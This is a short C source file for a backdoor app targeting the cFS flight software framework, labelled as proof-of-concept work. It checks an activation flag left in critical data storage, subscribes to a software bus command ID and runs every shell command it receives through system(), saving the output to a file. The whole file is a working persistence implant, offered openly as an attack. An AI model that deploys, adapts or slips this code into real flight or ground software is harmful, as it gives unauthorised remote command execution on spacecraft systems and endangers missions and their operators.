
/*
 * persistent_bd.c — Persistent cFS backdoor app (POC-28 + POC-27)
 * - Registers with SB on BD_CMD_MID (0x1CCC)
 * - Listens for shell commands via CCSDS pipe
 * - Reads CDS flag to decide activation
 * Compile: gcc -shared -fPIC -o bd_persist.so persistent_bd.c
 */
#include <stdlib.h>
#include <string.h>
#include "cfe.h"
#include "osapi.h"

#define BD_CMD_MID   0x1CCC
#define BD_PIPE_DEPTH 10
#define BD_CMD_CC     1

typedef struct {
    CFE_MSG_CommandHeader_t CmdHeader;
    char ShellCmd[64];
} BD_ShellCmd_t;

void BD_PersistMain(void) {
    CFE_ES_RegisterApp();

    /* Check CDS activation flag (written by POC-27) */
    CFE_ES_CDSHandle_t cds;
    uint8_t flag = 0;
    if (CFE_ES_RegisterCDS(&cds, 1, "BD.ActivateFlag") == CFE_ES_CDS_ALREADY_EXISTS) {
        CFE_ES_RestoreFromCDS(&flag, cds);
    }
    if (flag != 0x01) {
        CFE_ES_ExitApp(CFE_ES_RunStatus_APP_EXIT);
        return;
    }

    /* Subscribe to command pipe */
    CFE_SB_PipeId_t pipe;
    CFE_SB_CreatePipe(&pipe, BD_PIPE_DEPTH, "BD_PIPE");
    CFE_SB_Subscribe(CFE_SB_ValueToMsgId(BD_CMD_MID), pipe);

    CFE_ES_RunStatus_t run = CFE_ES_RunStatus_APP_RUN;
    while (CFE_ES_RunLoop(&run)) {
        CFE_SB_Buffer_t *buf;
        if (CFE_SB_ReceiveBuffer(&buf, pipe, 1000) == CFE_SUCCESS) {
            BD_ShellCmd_t *cmd = (BD_ShellCmd_t *)buf;
            char out_cmd[128];
            snprintf(out_cmd, sizeof(out_cmd),
                     "%.63s > /cf/bd_out.txt 2>&1", cmd->ShellCmd);
            system(out_cmd);
            CFE_SB_ReleaseMessageBuffer(buf);
        }
    }
    CFE_SB_DeletePipe(pipe);
    CFE_ES_ExitApp(run);
}
